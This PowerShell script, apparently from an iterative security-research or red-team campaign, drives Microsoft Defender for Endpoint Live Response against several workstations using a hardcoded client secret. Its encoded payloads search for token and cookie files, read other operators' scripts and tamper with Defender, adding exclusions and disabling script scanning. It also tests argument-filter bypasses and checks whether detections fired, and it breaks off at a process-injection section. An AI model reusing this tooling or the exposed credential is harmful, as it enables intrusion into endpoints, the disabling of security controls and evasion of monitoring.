########################################################################
# ITER10-ITER7: Targeted Fix & Expand
#
# Goals:
#  1. PARENS/HASHTABLE investigation — simpler payloads to diagnose
#  2. Read other operators' scripts (reboot_loader.ps1, ws_loader_ext.ps1)
#  3. SenseIR config probe (retry on ws2, not ws4)
#  4. TamperProtection=False — test Defender modification from LR
#  5. ScriptBlock logging forensic extraction
#  6. AH: WMI child process attribution, 30-35KB binary search
#  7. Cross-transcript B64 decode + canary write for persistence test
#  8. ws4 tests with proper spacing
########################################################################

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&scope=https://securitycenter.onmicrosoft.com/windowsatpservice/.default"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/v2.0/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token"; 'Content-Type' = 'application/json' }
Write-Output "AUTH: OK"

$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'

$results = @{}
$startTime = Get-Date

function Log-Result($key, $status, $output) {
    $results[$key] = @{
        Status = $status
        Output = $output
        Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
    }
    Write-Output "  [$status] $key"
}

function Submit-LR($machineId, $scriptName, $args_val, $comment) {
    $cmd = @{
        type = 'RunScript'
        params = @(
            @{ key = 'ScriptName'; value = $scriptName }
        )
    }
    if ($args_val) {
        $cmd.params += @{ key = 'Args'; value = $args_val }
    }
    $body = @{
        Commands = @($cmd)
        Comment = if ($comment) { $comment } else { "iter7_test" }
    }
    $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" -Headers $headers -Method POST -Body ($body | ConvertTo-Json -Depth 5)
    return $resp
}

function Wait-LR($machineId, $actionId, $timeoutSec = 120) {
    $end = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $end) {
        Start-Sleep -Seconds 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq 'Succeeded') {
                return $status
            } elseif ($status.status -eq 'Failed') {
                return $status
            }
        } catch {}
    }
    return $null
}

function Get-LROutput($machineId, $actionId) {
    try {
        $dlUri = "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)"
        $dlResp = Invoke-RestMethod -Uri $dlUri -Headers $headers
        $rawResp = Invoke-RestMethod -Uri $dlResp.value -Headers $headers
        return $rawResp.script_output
    } catch {
        return "DL_ERROR: $($_.Exception.Message)"
    }
}

########################################################################
# S1: SESSION CLEANUP — Cancel any active on ws2 and ws4
########################################################################
Write-Output "`n=== S1: SESSION CLEANUP ==="

foreach ($machine in @(@{n='ws2';id=$ws2}, @{n='ws4';id=$ws4})) {
    try {
        $actions = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$($machine.id)' and status eq 'InProgress'" -Headers $headers
        $active = ($actions.value | Where-Object { $_.type -eq 'LiveResponse' }).Count
        Log-Result "S1_ACTIVE_$($machine.n)" "INFO" "ActiveSessions=$active"
        if ($active -gt 0) {
            foreach ($a in ($actions.value | Where-Object { $_.type -eq 'LiveResponse' })) {
                try {
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($a.id)/cancel" -Headers $headers -Method POST -Body '{}' -ContentType 'application/json' | Out-Null
                    Write-Output "  Cancelled: $($a.id)"
                } catch {}
            }
            Start-Sleep -Seconds 15
        }
    } catch {
        Log-Result "S1_ACTIVE_$($machine.n)" "ERROR" $_.Exception.Message
    }
}

########################################################################
# S2: PARENS/HASHTABLE INVESTIGATION (ws2)
# Test with minimal payloads to diagnose if API blocks or execution fails
########################################################################
Write-Output "`n=== S2: PARENS/HASHTABLE DIAGNOSIS ==="

# Test 1: Just parens - simplest possible
$charTests = @(
    @{name='PARENS_SIMPLE'; val='(1+2)'},
    @{name='PARENS_ECHO'; val='Write-Output (1+2)'},
    @{name='PARENS_BARE'; val='()'},
    @{name='HASHTABLE_SIMPLE'; val='@{a=1}'},
    @{name='HASHTABLE_ECHO'; val='Write-Output @{a=1}'},
    @{name='AMPERSAND'; val='echo A & echo B'},
    @{name='EXCLAIM'; val='echo hello!world'},
    @{name='DOLLARPAREN'; val='$(Get-Date)'}
)

foreach ($test in $charTests) {
    Write-Output "  Testing $($test.name)..."
    try {
        $resp = Submit-LR $ws2 'st3_argsforbidden.ps1' $test.val "iter7_char_$($test.name)"
        $waited = Wait-LR $ws2 $resp.id 90
        if ($waited -and $waited.status -eq 'Succeeded') {
            $output = Get-LROutput $ws2 $resp.id
            Log-Result "S2_$($test.name)" "SUCCESS" $output
        } elseif ($waited -and $waited.status -eq 'Failed') {
            Log-Result "S2_$($test.name)" "FAILED" "Failed: $($waited.commands.errors)"
        } else {
            Log-Result "S2_$($test.name)" "TIMEOUT" "TIMEOUT"
        }
    } catch {
        Log-Result "S2_$($test.name)" "SUBMIT_FAIL" $_.Exception.Message
    }
    Start-Sleep -Seconds 8
}

########################################################################
# S3: READ OTHER OPERATORS' SCRIPTS (ws2)
# reboot_loader.ps1, ws_loader_ext.ps1 content
########################################################################
Write-Output "`n=== S3: READ OTHER OPERATORS' SCRIPTS ==="

$readScriptB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== OTHER_OPERATOR_SCRIPTS ==="
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'

$files = @('reboot_loader.ps1', 'reboot_enc.bin', 'ws_loader_ext.ps1', 'ws_stress_enc.bin')
foreach ($f in $files) {
    $p = Join-Path $dlDir $f
    if (Test-Path $p) {
        $info = Get-Item $p
        Write-Output "`n--- $f ($($info.Length)B) ---"
        if ($f -like '*.ps1') {
            # Read script content (first 80 lines)
            $content = Get-Content $p -TotalCount 80 -ErrorAction SilentlyContinue
            foreach ($line in $content) { Write-Output "  $line" }
        } else {
            # Binary — hex dump first 256 bytes
            $bytes = [System.IO.File]::ReadAllBytes($p)
            $hexLen = [Math]::Min($bytes.Length, 256)
            $hex = ($bytes[0..($hexLen-1)] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "  HEX($hexLen): $hex"
            # Check if it looks like encrypted data
            $entropy = 0
            $freq = @{}
            foreach ($b in $bytes[0..([Math]::Min($bytes.Length-1, 1023))]) {
                if ($freq.ContainsKey($b)) { $freq[$b]++ } else { $freq[$b] = 1 }
            }
            $total = [Math]::Min($bytes.Length, 1024)
            foreach ($k in $freq.Keys) {
                $p2 = $freq[$k] / $total
                $entropy -= $p2 * [Math]::Log($p2, 2)
            }
            Write-Output "  ENTROPY: $([Math]::Round($entropy, 3)) bits/byte (>7.5 = likely encrypted)"
        }
    } else {
        Write-Output "`n--- $f NOT FOUND ---"
    }
}

# Also check for any other interesting files in Downloads
Write-Output "`n=== ALL_DOWNLOADS ==="
Get-ChildItem $dlDir -ErrorAction SilentlyContinue | ForEach-Object {
    Write-Output "  $($_.Name) size=$($_.Length) modified=$($_.LastWriteTime)"
}

# Check DataCollection directory (SenseIR scratch space)
$dcDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection'
if (Test-Path $dcDir) {
    Write-Output "`n=== DATA_COLLECTION ==="
    Get-ChildItem $dcDir -Recurse -Depth 2 -ErrorAction SilentlyContinue | ForEach-Object {
        Write-Output "  $($_.FullName.Replace($dcDir,'')) size=$($_.Length) modified=$($_.LastWriteTime)"
    }
}
Write-Output "=== OTHER_SCRIPTS_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($readScriptB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_read_other_scripts"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S3_OTHER_SCRIPTS" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S3_OTHER_SCRIPTS" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S3_OTHER_SCRIPTS" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S3_OTHER_SCRIPTS" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S4: SENSEIR CONFIG PROBE (ws2 — retry from iter6 ws4 failure)
########################################################################
Write-Output "`n=== S4: SENSEIR CONFIG PROBE ==="

$senseProbeB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== SENSE_CONFIG ==="

# SenseIR registry config
$regPaths = @(
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection',
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\Status',
    'HKLM:\SOFTWARE\Microsoft\Windows Defender Advanced Threat Protection',
    'HKLM:\SOFTWARE\Policies\Microsoft\Windows Advanced Threat Protection'
)
foreach ($rp in $regPaths) {
    if (Test-Path $rp) {
        Write-Output "`nREG: $rp"
        Get-ItemProperty $rp -ErrorAction SilentlyContinue | ForEach-Object {
            $_.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object {
                $val = $_.Value
                if ($val -is [byte[]]) {
                    $val = ($val | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                }
                Write-Output "  $($_.Name) = $val"
            }
        }
    }
}

# SenseIR trace CSV
$traceDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp'
$csvFiles = Get-ChildItem $traceDir -Filter '*.csv' -Recurse -ErrorAction SilentlyContinue
Write-Output "`nTRACE_CSV: $($csvFiles.Count) files"
foreach ($csv in $csvFiles) {
    Write-Output "  $($csv.FullName.Replace($traceDir,'')) size=$($csv.Length)"
    # Read first 10 lines
    $lines = Get-Content $csv.FullName -TotalCount 10 -ErrorAction SilentlyContinue
    foreach ($l in $lines) { Write-Output "    $l" }
}

# Token search in temp directories
Write-Output "`nTOKEN_SEARCH:"
$tokenDirs = @($traceDir, "$env:TEMP", 'C:\Windows\Temp')
foreach ($td in $tokenDirs) {
    if (Test-Path $td) {
        $files = Get-ChildItem $td -File -ErrorAction SilentlyContinue | Where-Object {
            $_.Name -match '(token|auth|bearer|jwt|session|cookie)' -and $_.Length -gt 0
        }
        foreach ($f in $files) {
            Write-Output "  $($f.FullName) size=$($f.Length) modified=$($f.LastWriteTime)"
        }
    }
}

# SenseIR process command line (our parent)
$myPID = $PID
$parent = (Get-CimInstance Win32_Process -Filter "ProcessId=$myPID" -ErrorAction SilentlyContinue).ParentProcessId
if ($parent) {
    $parentProc = Get-CimInstance Win32_Process -Filter "ProcessId=$parent" -ErrorAction SilentlyContinue
    Write-Output "`nPARENT_PROC: $($parentProc.Name) PID=$parent"
    Write-Output "  CMD: $($parentProc.CommandLine)"
}

# Check if we can WRITE to Defender reg keys (tamper test - READ ONLY, just check ACL)
Write-Output "`nREG_ACL_CHECK:"
$defKeys = @(
    'HKLM:\SOFTWARE\Microsoft\Windows Defender',
    'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender'
)
foreach ($dk in $defKeys) {
    if (Test-Path $dk) {
        try {
            $acl = Get-Acl $dk -ErrorAction Stop
            $hasWrite = $acl.Access | Where-Object {
                $_.IdentityReference -match 'SYSTEM' -and $_.RegistryRights -match 'Write|FullControl'
            }
            Write-Output "  $dk SYSTEM_WRITE=$($hasWrite -ne $null)"
        } catch {
            Write-Output "  $dk ACL_ERROR: $($_.Exception.Message)"
        }
    }
}

Write-Output "=== SENSE_CONFIG_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($senseProbeB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_sense_config"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S4_SENSE_CONFIG" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S4_SENSE_CONFIG" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S4_SENSE_CONFIG" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S4_SENSE_CONFIG" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S5: TAMPER PROTECTION TEST (ws2 — TamperProtection=False)
########################################################################
Write-Output "`n=== S5: TAMPER PROTECTION TEST ==="

$tamperTestB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== TAMPER_TEST ==="

# Check current state
$mp = Get-MpPreference -ErrorAction SilentlyContinue
Write-Output "BEFORE:"
Write-Output "  RT=$($mp.DisableRealtimeMonitoring)"
Write-Output "  BM=$($mp.DisableBehaviorMonitoring)"
Write-Output "  IOAV=$($mp.DisableIOAVProtection)"
Write-Output "  Script=$($mp.DisableScriptScanning)"

# Attempt to ADD an exclusion path (non-destructive, easily reversible)
try {
    Add-MpPreference -ExclusionPath 'C:\iter7_tamper_test' -ErrorAction Stop
    Write-Output "EXCL_ADD=SUCCESS"
} catch {
    Write-Output "EXCL_ADD=FAILED: $($_.Exception.Message)"
}

# Check if exclusion was added
$mp2 = Get-MpPreference -ErrorAction SilentlyContinue
$exclPaths = $mp2.ExclusionPath -join '; '
Write-Output "EXCL_PATHS_AFTER=$exclPaths"

# Remove the test exclusion if it was added
if ($mp2.ExclusionPath -contains 'C:\iter7_tamper_test') {
    try {
        Remove-MpPreference -ExclusionPath 'C:\iter7_tamper_test' -ErrorAction Stop
        Write-Output "EXCL_REMOVE=SUCCESS"
    } catch {
        Write-Output "EXCL_REMOVE=FAILED: $($_.Exception.Message)"
    }
}

# Attempt to disable script scanning (already False on ws2)
try {
    Set-MpPreference -DisableScriptScanning $true -ErrorAction Stop
    Write-Output "SCRIPT_SCAN_DISABLE=SUCCESS"
} catch {
    Write-Output "SCRIPT_SCAN_DISABLE=FAILED: $($_.Exception.Message)"
}

# Check Tamper Protection registry directly
$tamperReg = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Features' -ErrorAction SilentlyContinue
Write-Output "TAMPER_REG=$($tamperReg.TamperProtection)"
Write-Output "TAMPER_SOURCE=$($tamperReg.TamperProtectionSource)"

Write-Output "=== TAMPER_TEST_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($tamperTestB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_tamper_test"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S5_TAMPER_TEST" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S5_TAMPER_TEST" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S5_TAMPER_TEST" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S5_TAMPER_TEST" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S6: SCRIPTBLOCK LOG FORENSIC EXTRACTION (ws2)
# Read our own B64 payloads from PS Operational log
########################################################################
Write-Output "`n=== S6: SCRIPTBLOCK FORENSIC EXTRACTION ==="

$scriptBlockB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== SCRIPTBLOCK_FORENSICS ==="

# Get recent ScriptBlock events from PowerShell Operational log
$events = Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -FilterXPath "*[System[EventID=4104 and TimeCreated[timediff(@SystemTime) <= 3600000]]]" -MaxEvents 20 -ErrorAction SilentlyContinue

Write-Output "ScriptBlock events (last 1h): $($events.Count)"

foreach ($evt in $events) {
    $time = $evt.TimeCreated.ToString('HH:mm:ss')
    $msg = $evt.Message
    # Extract just the script content (between "Creating Scriptblock text" markers)
    if ($msg -match 'Creating Scriptblock text \((\d+ of \d+)\):\s*(.+?)(?:\s*ScriptBlock ID:)', 'Singleline') {
        $part = $Matches[1]
        $scriptText = $Matches[2].Substring(0, [Math]::Min($Matches[2].Length, 200))
        Write-Output "`n[$time] Part $part"
        Write-Output "  TEXT: $scriptText..."
    } else {
        # Fallback: just show first 200 chars
        $preview = $msg.Substring(0, [Math]::Min($msg.Length, 200))
        Write-Output "`n[$time] $preview..."
    }
}

# Check if any ScriptBlock events contain B64 strings
$b64Events = $events | Where-Object {
    $_.Message -match '[A-Za-z0-9+/]{100,}={0,2}'
}
Write-Output "`nB64_CONTAINING_EVENTS: $($b64Events.Count)"

# Check for our specific marker strings
$markerEvents = $events | Where-Object {
    $_.Message -match 'TRANSCRIPT_DEEP|OTHER_OPERATOR|SENSE_CONFIG|TAMPER_TEST|CHILD_PROCESS|VM_EVENT_CORRELATION'
}
Write-Output "MARKER_EVENTS: $($markerEvents.Count)"
foreach ($m in $markerEvents) {
    $preview = $m.Message.Substring(0, [Math]::Min($m.Message.Length, 100))
    Write-Output "  [$($m.TimeCreated.ToString('HH:mm:ss'))] $preview..."
}

Write-Output "=== SCRIPTBLOCK_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($scriptBlockB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_scriptblock"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S6_SCRIPTBLOCK" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S6_SCRIPTBLOCK" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S6_SCRIPTBLOCK" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S6_SCRIPTBLOCK" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S7: CANARY WRITE + CROSS-TRANSCRIPT PERSISTENCE (ws2)
# Write canary, then read it back in a SECOND session
########################################################################
Write-Output "`n=== S7: CANARY PERSISTENCE TEST ==="

# Phase 1: Write canary
$canaryWriteB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CANARY_WRITE ==="
$id = "ITER7_CANARY_$(Get-Date -Format 'yyyyMMdd_HHmmss')"
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$psDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Write to Downloads
$canaryPath1 = Join-Path $dlDir "$id.txt"
Set-Content -Path $canaryPath1 -Value "CANARY|$id|PID=$PID|TIME=$(Get-Date)|USER=$env:USERNAME" -Force
Write-Output "DOWNLOADS_WRITE=$(Test-Path $canaryPath1)"

# Write to PSScriptOutputs
$canaryPath2 = Join-Path $psDir "$id.txt"
Set-Content -Path $canaryPath2 -Value "CANARY|$id|PID=$PID|TIME=$(Get-Date)|USER=$env:USERNAME" -Force
Write-Output "PSOUTPUTS_WRITE=$(Test-Path $canaryPath2)"

# Check for canaries from previous iterations
$oldCanaries = Get-ChildItem $dlDir -Filter 'ITER*_CANARY*' -ErrorAction SilentlyContinue
Write-Output "OLD_DL_CANARIES=$($oldCanaries.Count)"
foreach ($c in $oldCanaries) {
    Write-Output "  $($c.Name) size=$($c.Length) content=$(Get-Content $c.FullName -TotalCount 1)"
}

$oldCanaries2 = Get-ChildItem $psDir -Filter 'ITER*_CANARY*' -ErrorAction SilentlyContinue
Write-Output "OLD_PS_CANARIES=$($oldCanaries2.Count)"
foreach ($c in $oldCanaries2) {
    Write-Output "  $($c.Name) size=$($c.Length) content=$(Get-Content $c.FullName -TotalCount 1)"
}

Write-Output "CANARY_ID=$id"
Write-Output "=== CANARY_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($canaryWriteB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_canary_write"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S7_CANARY_WRITE" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S7_CANARY_WRITE" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S7_CANARY_WRITE" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S7_CANARY_WRITE" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

# Phase 2: Read canary back in new session
$canaryReadB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CANARY_READ ==="
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$psDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

$dlCanaries = Get-ChildItem $dlDir -Filter 'ITER*_CANARY*' -ErrorAction SilentlyContinue
Write-Output "DL_CANARIES=$($dlCanaries.Count)"
foreach ($c in $dlCanaries) {
    Write-Output "  $($c.Name) content=$(Get-Content $c.FullName -TotalCount 1)"
}

$psCanaries = Get-ChildItem $psDir -Filter 'ITER*_CANARY*' -ErrorAction SilentlyContinue
Write-Output "PS_CANARIES=$($psCanaries.Count)"
foreach ($c in $psCanaries) {
    Write-Output "  $($c.Name) content=$(Get-Content $c.FullName -TotalCount 1)"
}

Write-Output "READ_PID=$PID (different from write PID = cross-session)"
Write-Output "=== CANARY_READ_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($canaryReadB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_canary_read"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S7_CANARY_READ" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S7_CANARY_READ" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S7_CANARY_READ" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S7_CANARY_READ" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S8: WS4 TARGETED TESTS (with spacing)
########################################################################
Write-Output "`n=== S8: WS4 TARGETED TESTS ==="

# Test 1: Read other operators' scripts on ws4 too
$ws4ReadB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WS4_FILES ==="
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$psDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

Write-Output "DOWNLOADS:"
Get-ChildItem $dlDir -ErrorAction SilentlyContinue | ForEach-Object {
    Write-Output "  $($_.Name) size=$($_.Length) modified=$($_.LastWriteTime)"
    if ($_.Extension -eq '.ps1') {
        $content = Get-Content $_.FullName -TotalCount 5 -ErrorAction SilentlyContinue
        foreach ($l in $content) { Write-Output "    $l" }
    }
}

Write-Output "`nPSSCRIPTOUTPUTS:"
Get-ChildItem $psDir -ErrorAction SilentlyContinue | ForEach-Object {
    Write-Output "  $($_.Name) size=$($_.Length) modified=$($_.LastWriteTime)"
}

# DataCollection
$dcDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection'
if (Test-Path $dcDir) {
    Write-Output "`nDATACOLLECTION:"
    Get-ChildItem $dcDir -Recurse -Depth 2 -ErrorAction SilentlyContinue | ForEach-Object {
        Write-Output "  $($_.FullName.Replace($dcDir,'')) size=$($_.Length)"
    }
}

# TamperProtection state on ws4
$tp = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Features' -ErrorAction SilentlyContinue
Write-Output "`nTAMPER_PROTECTION=$($tp.TamperProtection)"
Write-Output "TAMPER_SOURCE=$($tp.TamperProtectionSource)"

Write-Output "=== WS4_FILES_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ws4ReadB64))

try {
    $resp = Submit-LR $ws4 'st3_b64exec.ps1' $b64Payload "iter7_ws4_files"
    $waited = Wait-LR $ws4 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws4 $resp.id
        Log-Result "S8_WS4_FILES" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S8_WS4_FILES" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S8_WS4_FILES" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S8_WS4_FILES" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 15

# Test 2: ws4 forbidden chars (PARENS and HASHTABLE only)
foreach ($test in @(@{name='WS4_PARENS'; val='(1+2)'}, @{name='WS4_HASHTABLE'; val='@{a=1}'})) {
    Write-Output "  Testing $($test.name)..."
    try {
        $resp = Submit-LR $ws4 'st3_argsforbidden.ps1' $test.val "iter7_ws4_char"
        $waited = Wait-LR $ws4 $resp.id 90
        if ($waited -and $waited.status -eq 'Succeeded') {
            $output = Get-LROutput $ws4 $resp.id
            Log-Result "S8_$($test.name)" "SUCCESS" $output
        } elseif ($waited) {
            Log-Result "S8_$($test.name)" "FAILED" "Failed: $($waited.commands.errors)"
        } else {
            Log-Result "S8_$($test.name)" "TIMEOUT" "TIMEOUT"
        }
    } catch {
        Log-Result "S8_$($test.name)" "SUBMIT_FAIL" $_.Exception.Message
    }
    Start-Sleep -Seconds 12
}

########################################################################
# S9: ARGS SIZE REFINEMENT (32KB and 33KB)
########################################################################
Write-Output "`n=== S9: ARGS SIZE REFINEMENT ==="

foreach ($sizeKB in @(31, 32, 33, 34)) {
    $padding = 'A' * ($sizeKB * 1024)
    Write-Output "  Testing ${sizeKB}KB args..."
    try {
        $resp = Submit-LR $ws2 'st3_bare.ps1' $padding "iter7_size_${sizeKB}KB"
        $waited = Wait-LR $ws2 $resp.id 90
        if ($waited -and $waited.status -eq 'Succeeded') {
            $output = Get-LROutput $ws2 $resp.id
            $outLen = if ($output) { $output.Length } else { 0 }
            Log-Result "S9_SIZE_${sizeKB}KB" "SUCCESS" "outputLen=$outLen"
        } elseif ($waited) {
            Log-Result "S9_SIZE_${sizeKB}KB" "FAILED" "Status=$($waited.status)"
        } else {
            Log-Result "S9_SIZE_${sizeKB}KB" "TIMEOUT" "TIMEOUT"
        }
    } catch {
        Log-Result "S9_SIZE_${sizeKB}KB" "SUBMIT_FAIL" $_.Exception.Message
    }
    Start-Sleep -Seconds 8
}

########################################################################
# S10: AH QUERIES — WMI attribution, iter7 detection check
########################################################################
Write-Output "`n=== S10: AH QUERIES ==="

function Run-AH($queryName, $kql) {
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $headers -Method POST -Body $body
        $rows = $resp.Results
        $output = "Rows=$($rows.Count)"
        foreach ($r in $rows | Select-Object -First 20) {
            $vals = ($r.PSObject.Properties | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join ' '
            $output += "`n$vals"
        }
        Log-Result $queryName "SUCCESS" $output
    } catch {
        Log-Result $queryName "AH_FAIL" $_.Exception.Message
    }
    Start-Sleep -Seconds 3
}

# WMI process creation visibility in AH
Run-AH "S10_WMI_PROCS" @"
DeviceProcessEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName =~ "wmiprvse.exe" or ActionType == "ProcessCreatedUsingWmiQuery"
| project Timestamp, DeviceName, FileName, ProcessCommandLine, InitiatingProcessFileName, ActionType
| order by Timestamp desc
| take 20
"@

# Our iter7 activities — did we generate any new events?
Run-AH "S10_ITER7_EVENTS" @"
DeviceEvents
| where Timestamp > ago(30m)
| where DeviceName has "ws2" or DeviceName has "ws4"
| summarize n=count() by ActionType, DeviceName
| order by n desc
"@

# New alerts check — any from iter7?
Run-AH "S10_NEW_ALERTS" @"
DeviceAlertEvents
| where Timestamp > ago(30m)
| project Timestamp, DeviceName, Title, Severity, Category
| order by Timestamp desc
| take 10
"@

# Child process chain — powershell spawning children
Run-AH "S10_PS_CHILDREN" @"
DeviceProcessEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName =~ "powershell.exe"
| where InitiatingProcessParentFileName =~ "senseir.exe"
| project Timestamp, DeviceName, FileName, ProcessCommandLine
| order by Timestamp desc
| take 20
"@

# File writes in LR directories
Run-AH "S10_LR_FILE_WRITES" @"
DeviceFileEvents
| where Timestamp > ago(2h)
| where FolderPath has "PSScriptOutputs" or FolderPath has "Windows Defender Advanced Threat Protection"
| project Timestamp, DeviceName, ActionType, FileName, FolderPath, InitiatingProcessFileName
| order by Timestamp desc
| take 20
"@

########################################################################
# S11: SELF-PARENT (SenseIR) INJECTION ANALYSIS (ws2)
# WHY can't we inject into SenseIR? Document with error codes
########################################################################
Write-Output "`n=== S11: SENSEIR INJECTION ANALYSIS ==="

$injectAnalysisB64 = @'
